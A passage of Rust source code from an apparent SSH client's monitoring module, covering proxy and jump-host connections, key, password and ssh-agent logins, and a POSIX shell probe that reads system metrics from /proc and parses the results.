                crate::dial::socks5(p_host, p_port, (auth.host.as_str(), auth.port), card.as_ref()),
            )
            .await
            .map_err(|_| format!("SOCKS5 proxy {} timed out", proxy_addr))?
            .map_err(|e| format!("SOCKS5: {}", e))?;
            // Socks5Stream derefs to the proxy socket (see monitor_client_config).
            crate::apply_tcp_keepalive(&stream);
            Ok(Box::new(stream))
        }
        "http" => {
            let p_host = auth.proxy_host.as_deref().filter(|s| !s.is_empty())
                .ok_or("HTTP proxy host is empty")?;
            let p_port = auth.proxy_port.unwrap_or(8080);
            let proxy_addr = format!("{}:{}", p_host, p_port);
            let mut tcp = tokio::time::timeout(
                connect_timeout,
                crate::dial::connect_via(p_host, p_port, card.as_ref()),
            )
            .await
            .map_err(|_| format!("HTTP proxy {} timed out", proxy_addr))?
            .map_err(|e| format!("HTTP proxy TCP: {}", e))?;
            let _ = tcp.set_nodelay(true);
            crate::apply_tcp_keepalive(&tcp);
            if !crate::http_connect_host_ok(&auth.host) {
                return Err(format!("'{}' can't be asked of an HTTP proxy: a host has no spaces or control characters.", auth.host.escape_debug()));
            }
            tokio::time::timeout(
                connect_timeout,
                crate::dial::http_tunnel(&mut tcp, &auth.host, auth.port),
            )
            .await
            .map_err(|_| format!("HTTP CONNECT to {}:{} timed out", auth.host, auth.port))?
            .map_err(|e| format!("HTTP CONNECT: {}", e))?;
            Ok(Box::new(tcp))
        }
        _ => {
            let stream = tokio::time::timeout(
                connect_timeout,
                crate::dial::connect_via(&auth.host, auth.port, card.as_ref()),
            )
            .await
            .map_err(|_| format!("TCP connect to {}:{} timed out", auth.host, auth.port))?
            .map_err(|e| format!("TCP: {}", e))?;
            let _ = stream.set_nodelay(true);
            crate::apply_tcp_keepalive(&stream);
            Ok(Box::new(stream))
        }
    }
}

/// How the monitor logs in to a node.
#[derive(Debug, PartialEq)]
enum Login {
    /// The node's saved key, with its saved passphrase if any.
    Key { pem: String, passphrase: Option<String> },
    /// The node's saved password: only when no key is saved.
    Password(String),
    /// Neither is saved: the keys an ssh-agent on this device holds, without
    /// its security keys (`log_in_with_agent`). Only with the device's "Use
    /// keys from an ssh-agent" setting on, or for a node set to log in that way.
    Agent,
}

/// How to log in, from the resolved `NodeAuth` and the device's "Use keys from
/// an ssh-agent" setting (`use_agent`). A vault entry of type "key" yields the
/// key and its passphrase; a "password" entry yields the password. An empty
/// key body or password counts as none.
fn classify_auth(auth: &NodeAuth, use_agent: bool) -> Result<Login, String> {
    if let Some(pem) = auth.private_key.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        return Ok(Login::Key { pem: pem.to_string(), passphrase: auth.passphrase.clone() });
    }
    if let Some(password) = auth.password.as_ref().filter(|p| !p.is_empty()) {
        return Ok(Login::Password(password.clone()));
    }
    // A node saved without its password is asked for it at connect time
    // (issue #30), but monitoring has no UI to ask on.
    if (use_agent || auth.via_agent) && cfg!(desktop) {
        Ok(Login::Agent)
    } else if cfg!(desktop) {
        Err(NO_SAVED_LOGIN.into())
    } else {
        // A phone or tablet has no ssh-agent, nor the setting.
        Err(NO_SAVED_LOGIN_NO_AGENT.into())
    }
}

/// Whether a login to this node goes through the ssh-agent's keys.
fn login_uses_agent(auth: &NodeAuth, use_agent: bool) -> bool {
    matches!(classify_auth(auth, use_agent), Ok(Login::Agent))
}

const NO_SAVED_LOGIN: &str = "No password or key is saved for this node, and monitoring can't ask for one. Save a password or key, or turn on \"Use keys from an ssh-agent\" in Settings and load the key into the agent.";
const NO_SAVED_LOGIN_NO_AGENT: &str = "No password or key is saved for this node, and monitoring can't ask for one. Save a password or key to monitor it.";
const NO_AGENT_WITH_KEY: &str = "No password or key is saved for this node, and no ssh-agent with a key was found. Save a password or key, or load the key into an ssh-agent.";
const DROPPED_AT_LOGIN: &str = "The server ended the connection during the login";
const IDENTITIES_ONLY: &str = "No password or key is saved for this node, and ~/.ssh/config sets IdentitiesOnly yes for it, so the keys in an ssh-agent aren't used. Save a password or key to monitor it.";
const AGENT_LOOKUP_SLOW: &str = "No password or key is saved for this node, and looking for an ssh-agent took too long. Save a password or key, or check that the agent is running.";
/// Added to the message when the agent didn't sign (`MonitorEntry::agent_stopped`).
const AGENT_STOPPED: &str = "So that its prompts don't keep coming back, monitoring stops using the agent for this node until you pause and resume it.";

/// The most the look for an ssh-agent may take. Each place it looks bounds
/// its own wait (3 s to connect, 3 s to list keys); Windows looks in up to
/// three places.
const AGENT_LOOKUP_LIMIT: Duration = Duration::from_secs(20);
/// The least time the agent's part of a login gets, whatever the connect
/// timeout: the agent may show a prompt to approve the key's use.
const AGENT_LOGIN_MIN: Duration = Duration::from_secs(30);

/// The limit for the agent's part of a login.
fn agent_login_limit(connect_timeout: Duration) -> Duration {
    (connect_timeout * 2).max(AGENT_LOGIN_MIN)
}

/// The limit for a whole connect, login included. Reaching the address has
/// `connect_timeout` and the handshake twice that; the logins after it had
/// none, and get one more. A login with the agent's keys gets the agent's
/// limits on top, so their own errors, which name the agent, come first.
fn connect_limit(connect_timeout: Duration, via_agent: bool) -> Duration {
    let base = connect_timeout * 4;
    if via_agent {
        base + AGENT_LOOKUP_LIMIT + agent_login_limit(connect_timeout)
    } else {
        base
    }
}

/// Why a connect failed: the message for the node's status line, and whether
/// the ssh-agent was asked to sign and didn't (`MonitorEntry::agent_stopped`).
#[derive(Debug)]
struct ConnectError {
    message: String,
    agent_unsigned: bool,
}

impl From<String> for ConnectError {
    fn from(message: String) -> Self {
        Self { message, agent_unsigned: false }
    }
}

impl From<&str> for ConnectError {
    fn from(message: &str) -> Self {
        message.to_string().into()
    }
}

/// What `~/.ssh/config` says about the ssh-agent for a node, for a login with
/// the agent's keys (`Login::Agent`).
#[derive(Debug, Clone, Default)]
struct AgentConfig {
    /// `IdentityAgent`, when it applies: only that agent, or none.
    identity_agent: Option<crate::ssh_config::IdentityAgent>,
    /// `IdentitiesOnly yes`: only the key files the config names are used, so
    /// none of the agent's keys, as in a session (`agent_allowed` in lib.rs).
    identities_only: bool,
}

/// The ssh-agent for a node with no saved password or key, as `~/.ssh/config`
/// allows. `Err` says why there's none, for the node's status line.
async fn agent_for_monitor(config: &AgentConfig) -> Result<crate::agent_auth::AgentSession, String> {
    if config.identities_only {
        return Err(IDENTITIES_ONLY.into());
    }
    let mut why: Option<String> = None;
    let found = crate::agent_auth::find_agent_for(config.identity_agent.clone(), |m| why = Some(m)).await;
    match (found, why) {
        (Some(agent), _) => Ok(agent),
        // The config ruled the agent out, and says why.
        (None, Some(why)) => Err(format!("No password or key is saved for this node. {why} Save a password or key to monitor it.")),
        (None, None) => Err(NO_AGENT_WITH_KEY.into()),
    }
}

/// Log in with the keys `agent` holds, leaving out its security keys
/// (`Offer::Unattended`). An agent that asks to approve each use of a key asks
/// once per connection, not per reading. `limit` bounds the whole offer, so an
/// agent that never answers (waiting on an approval nobody gives) can't hold
/// the poller; the error then names the agent, not the server. When the agent
/// was asked to sign and didn't, the error says so (`agent_unsigned`), and the
/// poller stops asking it.
async fn log_in_with_agent<H: client::Handler>(
    session: &mut client::Handle<H>,
    user: &str,
    agent: &mut crate::agent_auth::AgentSession,
    limit: Duration,
) -> Result<(), ConnectError> {
    use crate::agent_auth::{capitalized, offer_keys, AgentOutcome, Offer};
    let source = agent.source;
    let offered = tokio::time::timeout(limit, offer_keys(session, user, agent, Offer::Unattended, |_| {})).await;
    let unsigned = |message: String| ConnectError { message: format!("{message} {AGENT_STOPPED}"), agent_unsigned: true };
    match offered {
        Ok(Ok(AgentOutcome::Authenticated)) => Ok(()),
        Ok(Ok(AgentOutcome::PartialSuccess { .. })) => Err(format!(
            "The server accepted a key from {source} but asks for more, such as a password or a code, which monitoring can't give."
        )
        .into()),
        Ok(Ok(AgentOutcome::NotAccepted)) => Err(match agent.untried_keys() {
            0 => format!("The server didn't accept the keys from {source}. Save a password or key for this node to monitor it."),
            // The attempt budget kept some back (offer_keys logs the same).
            n => format!(
                "The server didn't accept the keys tried from {source}, which holds {n} more key{} that {} not tried: the server limits failed attempts. Save the key for this node to monitor it.",
                if n == 1 { "" } else { "s" },
                if n == 1 { "was" } else { "were" },
            ),
        }
        .into()),
        // Every key is a security key (the agent lists at least one key).
        Ok(Ok(AgentOutcome::NothingToOffer)) => Err(format!(
            "{} holds only security keys, which monitoring leaves out: they wait for a touch or a PIN. Save a password or key for this node to monitor it.",
            capitalized(source)
        )
        .into()),
        Ok(Err(russh::Error::Keys(e))) => Err(unsigned(format!(
            "{} would not sign with the key the server accepted ({e}).",
            capitalized(source)
        ))),
        Ok(Err(e)) => Err(format!("Logging in with keys from {source} failed: {e}").into()),
        Err(_) => Err(unsigned(format!(
            "Logging in with keys from {source} took too long: the agent may be waiting for an approval, a PIN or a touch."
        ))),
    }
}

/// russh client config for monitor connections. The algorithm lists and the
/// DH group-exchange bounds come from the SAME functions as the interactive
/// session's (`crate::build_ssh_client_config`), so the monitor negotiates the
/// same host-key type whose fingerprint that session stored and approved.
/// russh's default list would not: it prefers ECDSA P-384 / P-521 host keys
/// over RSA (a fingerprint nobody approved → the monitor refuses the host)
/// and drops the legacy algorithms older servers need.
fn monitor_client_config() -> client::Config {
    let mut config = client::Config::default();
    // No russh protocol keepalive, as for the interactive session
    // (`crate::build_ssh_client_config`): before login completes it sends
    // nothing and spun a CPU core while a slow server took its time over the
    // login. Idle traffic is covered without it: the polls themselves, and OS
    // TCP keepalive on the socket (open_transport) for long poll intervals.
    config.keepalive_interval = None;
    // No keepalive-count disconnect (russh's default of 3 drops a quiet
    // connection after ~2 min of server silence): each poll has its own
    // timeout, and a failed poll drops the handle and reconnects.
    config.keepalive_max = 0;
    config.preferred = crate::ssh_preferred_algorithms();
    config.gex = crate::ssh_gex_params();
    config
}

/// A server to log in to, as `~/.ssh/config` resolves it.
#[derive(Debug, Clone)]
struct Target {
    auth: NodeAuth,
    agent: AgentConfig,
    /// `UserKnownHostsFile`, paths expanded; none: OpenSSH's own files.
    known_hosts_files: Option<Vec<String>>,
    /// `HostKeyAlgorithms`, as written.
    host_key_algorithms: Option<String>,
}

/// The node, and its saved jump host if it goes through one, as
/// `~/.ssh/config` resolves them. `Err`: the config takes one of them a way
/// status checks don't go (`with_ssh_config`).
async fn targets(node: &Node) -> Result<(Target, Option<Target>), String> {
    let target = with_ssh_config(&node.auth, &node.name).await?;
    let jump = match node.auth.jump.as_deref() {
        Some(jump) => Some(with_ssh_config(jump, jump.called()).await.map_err(|why| at_jump(jump, &why))?),
        None => None,
    };
    Ok((target, jump))
}

impl NodeAuth {
    /// The server's name, or its address when it has none.
    fn called(&self) -> &str {
        self.name.as_deref().unwrap_or(&self.host)
    }
}

/// `why`, as said about the jump host.
fn at_jump(jump: &NodeAuth, why: &str) -> String {
    format!("Jump host {}: {why}", jump.called())
}

/// The node as `~/.ssh/config` resolves it: an alias's HostName and Port, and
/// its User when none is saved, plus what it says about host keys
/// (UserKnownHostsFile, HostKeyAlgorithms), which count here as in a terminal,
/// and about the ssh-agent (IdentityAgent, IdentitiesOnly) for a node with no
/// saved password or key.
/// The monitor takes nothing else from the config (no ProxyCommand /
/// ProxyJump or key files): in the background it never runs commands or asks
/// for anything. A node the config sends through a ProxyCommand or ProxyJump
/// (and that has no proxy of its own) isn't checked at all: `Err` says why.
async fn with_ssh_config(auth: &NodeAuth, node_name: &str) -> Result<Target, String> {
    let mut t = crate::ConfigTarget::resolve(&auth.host, auth.port, &auth.username, Some(node_name.to_string())).await;
    // A saved jump host comes first, as in the terminal.
    let own_route = match auth.proxy_type.as_str() {
        _ if auth.jump.is_some() => Some("jump host"),
        "socks5" => Some("SOCKS5 proxy"),
        "http" => Some("HTTP proxy"),
        _ => None,
    };
    match t.proxy(own_route) {
        Some(crate::ssh_config::Proxy::Command(_)) => Err(NOT_CHECKED_PROXY_COMMAND.into()),
        Some(crate::ssh_config::Proxy::Jump(_)) => Err(NOT_CHECKED_PROXY_JUMP.into()),
        _ => {
            let agent = AgentConfig {
                identity_agent: t.identity_agent(),
                identities_only: t.config.as_ref().is_some_and(|c| c.identities_only == Some(true)),
            };
            let user = t.user.clone();
            let known_hosts_files = t.known_hosts_files(&user);
            let host_key_algorithms = t.host_key_algorithms();
            let auth = NodeAuth { host: t.host, port: t.port, username: t.user, ..auth.clone() };
            Ok(Target { auth, agent, known_hosts_files, host_key_algorithms })
        }
    }
}

const NOT_CHECKED_PROXY_COMMAND: &str =
    "Not checked: ~/.ssh/config reaches this server through a ProxyCommand, which status checks don't run.";
const NOT_CHECKED_PROXY_JUMP: &str =
    "Not checked: ~/.ssh/config reaches this server through a ProxyJump, which status checks don't use.";

/// Connect and log in to `node`, through `jump` when it has a jump host, as
/// its terminal does: the jump host is logged in to with its own saved login
/// (its host key has to be trusted, as the node's has), then a channel through
/// it reaches the node. The jump host's connection comes back too, to be kept
/// as long as the node's. `use_agent` is the device's "Use keys from an
/// ssh-agent" setting.
async fn connect_for_monitor(
    db: &Db,
    node: &Target,
    jump: Option<&Target>,
    connect_timeout: Duration,
    use_agent: bool,
) -> Result<(russh::client::Handle<MonitorHandler>, Option<russh::client::Handle<MonitorHandler>>), ConnectError> {
    let Some(jump) = jump else {
        return log_in(db, node, connect_timeout, use_agent, None).await.map(|node| (node, None));
    };
    let at_jump = |e: ConnectError| ConnectError { message: at_jump(&jump.auth, &e.message), ..e };
    let via = log_in(db, jump, connect_timeout, use_agent, None).await.map_err(at_jump)?;
    let channel = crate::hop_channel(&via, &node.auth.host, node.auth.port).await.map_err(|e| at_jump(e.into()))?;
    let node = log_in(db, node, connect_timeout, use_agent, Some(Box::new(channel) as Box<dyn AsyncStream>)).await?;
    Ok((node, Some(via)))
}

/// Connect to one server and log in: over `via` (a channel through its jump
/// host) when given, else the way `open_transport` reaches it.
async fn log_in(
    db: &Db,
    target: &Target,
    connect_timeout: Duration,
    use_agent: bool,
    via: Option<Box<dyn AsyncStream>>,
) -> Result<russh::client::Handle<MonitorHandler>, ConnectError> {
    let auth = &target.auth;
    if auth.username.trim().is_empty() {
        // A node saved without a username is asked "Login as" when a terminal
        // connects (issue #54); monitoring can't ask, and falling back to root
        // would send this node's password to the wrong account.
        return Err(
            "No username is saved for this node — monitoring can't ask for one; save the username to monitor it".into(),
        );
    }
    let login = classify_auth(auth, use_agent)?;
    // Looked for before the server is contacted: without an agent that holds
    // a key there's nothing to log in with.
    let mut agent = match login {
        Login::Agent => match tokio::time::timeout(AGENT_LOOKUP_LIMIT, agent_for_monitor(&target.agent)).await {
            Ok(found) => Some(found?),
            Err(_) => return Err(AGENT_LOOKUP_SLOW.into()),
        },
        _ => None,
    };

    // Judges the host key, and asks the server for it, the way a session does,
    // so both get shown the key that's trusted.
    let trust = crate::known_hosts::for_host(target.known_hosts_files.clone(), &auth.host, auth.port).await;
    let mut config = monitor_client_config();
    let algorithms = target.host_key_algorithms.as_deref();
    crate::ask_for_trusted_host_keys(&mut config.preferred, db, &auth.host, auth.port, trust.as_ref(), algorithms, &mut Vec::new());
    let config = Arc::new(config);
    let refusal = Arc::new(std::sync::Mutex::new(None));

    let handler = MonitorHandler {
        db: Arc::clone(db),
        host: auth.host.clone(),
        port: auth.port,
        trust,
        refusal: Arc::clone(&refusal),
    };

    let transport = match via {
        Some(channel) => channel,
        None => open_transport(auth, connect_timeout).await?,
    };
    // Handshake budget mirrors the interactive path. We don't expose it
    // separately in settings; it's bounded by `connect_timeout` * 2 so very
    // chatty hosts (algorithm negotiation through a slow proxy) still get
    // a fair shake without hanging the UI.
    let handshake_budget = connect_timeout * 2;
    let mut session = tokio::time::timeout(
        handshake_budget,
        client::connect_stream(config, StreamBox(transport), handler),
    )
    .await
    .map_err(|_| format!("SSH handshake to {}:{} timed out", auth.host, auth.port))?
    .map_err(|e| refusal.lock().ok().and_then(|mut r| r.take()).unwrap_or_else(|| format!("SSH connect: {}", e)))?;

    // Auth order: the saved key first (more secure), the saved password only
    // when no key is saved (`classify_auth`). We DO NOT silently fall back
    // from a rejected key to password — that would risk leaking the password
    // to a server the user explicitly chose key auth for. With neither saved,
    // the keys an ssh-agent holds.
    let mut last_err: Option<String> = None;
    let mut accepted = false;
    let asks_for_more = |what: &str| {
        format!(
            "{}@{} asks for more than the saved {what}, such as a code, which monitoring can't give",
            auth.username, auth.host,
        )
    };

    // A security key's file holds only a handle, and signing with it would end
    // the session: only an ssh-agent can sign for it, and monitoring offers no
    // security key, not even an agent's (nobody is there to touch it). Looked
    // for before decoding too, so a missing passphrase isn't blamed.
    let security_key = || {
        format!(
            "the SSH key for {}@{} is a security key, which monitoring can't use: only an ssh-agent can sign with it",
            auth.username, auth.host,
        )
    };
    match &login {
        Login::Key { pem, .. } if crate::agent_auth::security_key_file(pem).is_some() => {
            last_err = Some(security_key());
        }
        Login::Key { pem, passphrase } => match crate::decode_private_key_blocking(pem, passphrase.as_deref()).await {
            Ok(kp) if crate::agent_auth::is_security_key(&kp.algorithm()) => last_err = Some(security_key()),
            Ok(kp) => {
                use russh::client::AuthResult;
                match crate::ssh_manager::authenticate_with_key_result(&mut session, &auth.username, kp).await {
                    Ok(AuthResult::Success) => accepted = true,
                    Ok(AuthResult::Failure { partial_success: true, .. }) => last_err = Some(asks_for_more("key")),
                    // russh reports a dropped connection this way too.
                    Ok(AuthResult::Failure { .. }) if session.is_closed() => last_err = Some(DROPPED_AT_LOGIN.into()),
                    Ok(AuthResult::Failure { .. }) => last_err = Some(format!(
                        "publickey auth rejected by {}@{}",
                        auth.username, auth.host,
                    )),
                    Err(e) => last_err = Some(format!("publickey: {}", e)),
                }
            }
            // Monitoring has no UI to prompt on (issue #30), so a key that needs
            // a passphrase we don't have is a clear, actionable error — not a
            // hang. The user saves the passphrase on the key to monitor it.
            Err(crate::KeyDecodeError::NeedsPassphrase) => {
                let saved = passphrase.as_deref().is_some_and(|p| !p.is_empty());
                last_err = Some(if saved {
                    format!(
                        "the saved passphrase doesn't unlock the SSH key for {}@{}",
                        auth.username, auth.host,
                    )
                } else {
                    format!(
                        "the SSH key for {}@{} is passphrase-protected but no passphrase is saved; monitoring can't ask for one — save it under Settings › SSH keys",
                        auth.username, auth.host,
                    )
                });
            }
            Err(crate::KeyDecodeError::Malformed(m)) => {
                last_err = Some(format!("could not decode private key: {}", m));
            }
        },
        // Only when no key is saved. A saved key that was rejected is
        // reported instead — see the comment above.
        Login::Password(p) => {
            use crate::ssh_manager::PasswordLogin;
            match crate::ssh_manager::authenticate_with_saved_password(&mut session, &auth.username, p).await {
                Ok(PasswordLogin::In) => accepted = true,
                Ok(PasswordLogin::WantsMore) => last_err = Some(asks_for_more("password")),
                Ok(PasswordLogin::Rejected) => last_err = Some(format!(
                    "password auth rejected by {}@{}",
                    auth.username, auth.host,
                )),
                Err(russh::Error::Disconnect) => last_err = Some(DROPPED_AT_LOGIN.into()),
                Err(e) => last_err = Some(format!("password: {}", e)),
            }
        }
        Login::Agent => {
            // Looked up above, before the server was contacted.
            let Some(agent) = agent.as_mut() else {
                return Err(NO_AGENT_WITH_KEY.into());
            };
            // Its own limit ends before the connect's (`connect_limit`), so
            // the error names the agent.
            log_in_with_agent(&mut session, &auth.username, agent, agent_login_limit(connect_timeout)).await?;
            accepted = true;
        }
    }

    if !accepted {
        return Err(last_err.unwrap_or_else(|| "auth failed".to_string()).into());
    }
    Ok(session)
}

// ---------------------------------------------------------------------------
// Polling: one composite script per cycle
// ---------------------------------------------------------------------------

/// Header lines for the built-in probe. Designed to run on the broadest
/// possible set of Linux distros — Debian/Ubuntu, RHEL/Fedora, Alpine
/// (busybox sh + busybox awk), embedded boxes with kernels predating
/// MemAvailable (~3.14), and minimal containers with only `/proc` mounted.
///
/// Tag-prefixed lines (`CPU …`, `MEM …` etc.) survive any MOTD or
/// shell-init noise the parser would otherwise have to filter. Each
/// command is wrapped to swallow stderr so a missing tool surfaces as a
/// missing tag in the parser (cleanly degraded) rather than a torrent of
/// "command not found" lines.
///
/// Only POSIX shell features + plain `awk` are used — no bash-isms, no
/// gawk extensions (`gensub`, length-of-array, etc.). Confirmed against
/// busybox 1.36 awk.
const BUILTIN_PROBE: &str = r#"
echo CPU $(awk '/^cpu /{print $2,$3,$4,$5,$6,$7,$8,$9}' /proc/stat 2>/dev/null)
echo MEM $(awk '
  /^MemTotal:/   {t=$2}
  /^MemAvailable:/ {a=$2; ok=1}
  /^MemFree:/    {f=$2}
  /^Buffers:/    {b=$2}
  /^Cached:/     {c=$2}
  END {
    # Kernels >= 3.14 have MemAvailable — use it directly. Older kernels
    # only have MemFree, so approximate "available" as Free + Buffers +
    # reclaimable Cached. Slightly optimistic but the best we can do.
    # printf, not print: a number worked out (rather than passed through as
    # the text it came in) is printed by mawk 1.3.3 — the awk on Debian 10
    # and Ubuntu 18.04 — as "4.29497e+09" once it passes about two billion.
    if (ok) printf "%.0f %.0f\n", t+0, a+0; else printf "%.0f %.0f\n", t+0, (f+b+c)+0
  }
' /proc/meminfo 2>/dev/null)
echo SWAP $(awk '
  /^SwapTotal:/{t=$2} /^SwapFree:/{f=$2}
  END {printf "%.0f %.0f\n", t+0, f+0}
' /proc/meminfo 2>/dev/null)
echo LOAD $(awk '{print $1; exit}' /proc/loadavg 2>/dev/null)
# Disk usage on root: -k forces 1024-byte blocks so total/used are in KiB,
# which the parser already expects. -P keeps the figures on the device's
# line: without it BusyBox's df puts a device name longer than 20 characters
# (Alpine's /dev/mapper/vg0-lv_root) on a line of its own. A df without -P
# gets the plain form; the columns ($2 total, $3 used) are the same.
D=$(df -Pk / 2>/dev/null) || D=$(df -k / 2>/dev/null)
echo DISK $(printf '%s\n' "$D" | awk 'NR==2 {print $2, $3; exit}')
# Network totals across all real interfaces (skip loopback). Tolerates
# both `eth0:` and `  eth0:` formatting variants found in /proc/net/dev.
echo NET $(awk '
  BEGIN{r=0; t=0}
  NR>2 {
    line=$0
    sub(/^[ \t]+/, "", line)
    if (line ~ /^lo:/) next
    gsub(":", " ", line)
    n=split(line, f, /[ \t]+/)
    if (n >= 10) { r += f[2]; t += f[10] }
  }
  # Byte totals pass two billion on any box that has moved a few gigabytes,
  # and mawk 1.3.3 would print those as "4.29497e+09".
  END {printf "%.0f %.0f\n", r+0, t+0}
' /proc/net/dev 2>/dev/null)
"#;

const CUSTOM_BEGIN: &str = "__SUB_C_BEGIN__";
const CUSTOM_END: &str = "__SUB_C_END__";

/// Random per-poll token for the custom-metric markers, so output from the
/// monitored host can't fake a marker it hasn't seen.
fn probe_nonce() -> String {
    use rand::Rng;
    let mut bytes = [0u8; 8];
    rand::rng().fill_bytes(&mut bytes);
    hex::encode(bytes)
}

/// Sentinel pair around each custom command's stdout so the parser can
/// recover the per-metric slice. The markers carry the metric's INDEX and a
/// per-poll nonce, never its id: the id comes from the stored (possibly
/// synced) config, and splicing it into the script let a crafted id — one
/// the UI never shows — inject extra shell commands. Each marker is printed
/// on a line of its own, so a command whose output has no trailing newline
/// (`printf 42`) still closes its block.
fn build_probe_script(customs: &[CustomMetric], nonce: &str) -> String {
    let mut s = String::from(BUILTIN_PROBE);
    for (idx, cm) in customs.iter().enumerate() {
        // The probe is sh's (remote_sh), but a custom command is the user's
        // own, written for the shell they type in: it runs in the account's
        // login shell ($SHELL), as it did when that shell read the whole
        // probe. It goes there as one quoted word, in a process of its own,
        // so a `cd` or `set -e` inside one user command can't bleed into the
        // next, and one that doesn't parse (an unclosed quote) fails alone:
        // sh reads the whole probe before it runs any of it, and the
        // built-in readings and the other metrics still come. A `# comment`
        // at its end ends with the word.
        s.push_str(&format!(
            "\nprintf '\\n%s\\n' '{begin}{nonce}_{idx}'\n\"${{SHELL:-/bin/sh}}\" -c {cmd} 2>/dev/null\nprintf '\\n%s\\n' '{end}{nonce}_{idx}'\n",
            begin = CUSTOM_BEGIN,
            end = CUSTOM_END,
            cmd = crate::docker::shq(&cm.command.replace('\r', "")),
        ));
    }
    s
}

#[derive(Debug, Clone, Default)]
struct RawSnapshot {
    ts: u64,
    /// Sum of all CPU jiffies, and the idle portion (idle + iowait). We
    /// compute usage as `(busy_now-busy_prev) / (total_now-total_prev)`.
    cpu_total: u64,
    cpu_idle: u64,
    mem_total_kb: u64,
    mem_avail_kb: u64,
    swap_total_kb: u64,
    swap_free_kb: u64,
    load1: f64,
    disk_total_kb: u64,
    disk_used_kb: u64,
    net_rx_bytes: u64,
    net_tx_bytes: u64,
    /// Per-custom-metric raw stdout slice (trimmed). Indexed by custom id.
    custom_text: HashMap<String, String>,
    /// The custom metric whose output was cut off at the per-poll cap, if
    /// any — reported as too large instead of "no output".
    truncated_custom: Option<String>,
}

async fn poll_once(
    handle: &russh::client::Handle<MonitorHandler>,
    customs: &[CustomMetric],
    poll_timeout: Duration,
) -> Result<RawSnapshot, String> {
    let nonce = probe_nonce();
    let script = build_probe_script(customs, &nonce);
    let channel = handle
        .channel_open_session()
        .await
        .map_err(|e| format!("open session: {}", e))?;
    // sh reads the probe whatever the login shell is (csh has no `2>`).
    // Sending it and reading what it prints share the time limit.
    let deadline = tokio::time::Instant::now() + poll_timeout;
    crate::remote_sh::run_script(&channel, &script, deadline)
        .await
        .map_err(|e| format!("exec: {}", e))?;
    let mut stream = channel.into_stream();
    let mut buf = Vec::with_capacity(4096);
    // The probe prints a few hundred bytes plus each custom metric's output.
    // Cap what one poll may return: a hostile or broken host that streams
    // without end would otherwise grow this buffer until the allocation fails
    // and the whole process (every session and tunnel) aborts. Hitting the
    // cap isn't a failed poll: stop reading, close the channel, and parse
    // what arrived — the built-in readings come first, and only the metric
    // that overflowed (plus any after it) misses this poll.
    const MAX_PROBE_OUTPUT: usize = 256 * 1024;
    let mut truncated = false;
    let read_fut = async {
        let mut tmp = [0u8; 2048];
        loop {
            match stream.read(&mut tmp).await {
                Ok(0) => break,
                Ok(n) => {
                    let room = MAX_PROBE_OUTPUT - buf.len();
                    if n > room {
                        buf.extend_from_slice(&tmp[..room]);
                        truncated = true;
                        break;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                }
                Err(_) => break,
            }
        }
    };
    tokio::time::timeout_at(deadline, read_fut)
        .await
        .map_err(|_| "probe script timed out".to_string())?;
    drop(stream);

    parse_probe(&String::from_utf8_lossy(&buf), &nonce, customs, truncated)
}

/// A count out of the probe. An awk that prints a big number its own way
/// ("4.29497e+09", mawk 1.3.3) still gives a figure rather than a zero, which
/// a byte total read as 0 would have shown as no network traffic at all.
fn count(s: &str) -> u64 {
    match s.parse::<u64>() {
        Ok(n) => n,
        Err(_) => match s.parse::<f64>() {
            // A float cast saturates, and the host's own figure is trusted no
            // further than that.
            Ok(v) if v.is_finite() && v >= 0.0 => v as u64,
            _ => 0,
        },
    }
}

fn parse_probe(
    text: &str,
    nonce: &str,
    customs: &[CustomMetric],
    truncated: bool,
) -> Result<RawSnapshot, String> {
    let mut snap = RawSnapshot::default();
    snap.ts = now_ms();
    // Two-pass: first carve out the custom blocks (anything between
    // BEGIN<nonce>_<idx> and END<nonce>_<idx> belongs to custom metric
    // `idx`, not to the built-in tag stream). Custom output can contain
    // multi-line text or even our own tag names without confusing the
    // built-in parser.
    //
    // Custom output comes from the monitored host, so it must not be able to
    // pass for a built-in reading (e.g. close its block early, then print
    // `DISK 100 1` to hide a full disk). The built-in probe runs first, so
    // its lines all precede the first custom block: after that block opens,
    // anything outside a block is dropped. Blocks are only recognised with
    // this poll's nonce, in script order, once each.
    let begin = format!("{}{}_", CUSTOM_BEGIN, nonce);
    let end = format!("{}{}_", CUSTOM_END, nonce);
    let mut builtin_lines: Vec<&str> = Vec::new();
    let mut seen_custom = false;
    let mut next_idx: usize = 0;
    let mut open: Option<usize> = None;
    let mut current_buf = String::new();
    for line in text.lines() {
        let t = line.trim();
        if open.is_none() {
            if let Some(rest) = t.strip_prefix(begin.as_str()) {
                if next_idx < customs.len() && rest.parse::<usize>().ok() == Some(next_idx) {
                    open = Some(next_idx);
                    seen_custom = true;
                    current_buf.clear();
                    continue;
                }
            }
        } else if let Some(rest) = t.strip_prefix(end.as_str()) {
            if let Some(idx) = open.filter(|&i| rest.parse::<usize>().ok() == Some(i)) {
                snap.custom_text.insert(customs[idx].id.clone(), current_buf.trim().to_string());
                open = None;
                next_idx += 1;
                current_buf.clear();
                continue;
            }
        }
        if open.is_some() {
            if !current_buf.is_empty() {
                current_buf.push('\n');
            }
            current_buf.push_str(line); // keep original (with leading whitespace)
        } else if !seen_custom {
            builtin_lines.push(t);
        }
    }
    // If a BEGIN had no matching END (custom command crashed), drop the
    // partial buffer — better than reporting half a value. When the output
    // was cut at the cap, the block still open is the one that overflowed.
    if truncated {
        snap.truncated_custom = open.map(|idx| customs[idx].id.clone());
    }
    for line in builtin_lines {
        if line.is_empty() {
            continue;
        }
        let mut it = line.split_whitespace();
        let tag = match it.next() {
            Some(t) => t,
            None => continue,
        };
        let rest: Vec<&str> = it.collect();
        match tag {
            "CPU" if rest.len() >= 4 => {
                // user nice system idle iowait irq softirq steal
                // Saturating arithmetic: the values come straight off the
                // monitored host's /proc/stat, so a malicious/compromised
                // server could send u64::MAX-scale tokens whose sum overflows
                // and panics this poller task in a debug build (overflow-checks
                // on). Saturate instead of trusting the remote input.
                let nums: Vec<u64> = rest.iter().map(|s| count(s)).collect();
                let total: u64 = nums.iter().fold(0u64, |acc, &n| acc.saturating_add(n));
                let idle = nums.get(3).copied().unwrap_or(0)
                    .saturating_add(nums.get(4).copied().unwrap_or(0));
                snap.cpu_total = total;
                snap.cpu_idle = idle;
            }
            "MEM" if rest.len() >= 2 => {
                snap.mem_total_kb = count(rest[0]);
                snap.mem_avail_kb = count(rest[1]);
            }
            "SWAP" if rest.len() >= 2 => {
                snap.swap_total_kb = count(rest[0]);
                snap.swap_free_kb = count(rest[1]);
            }
            "LOAD" if !rest.is_empty() => {
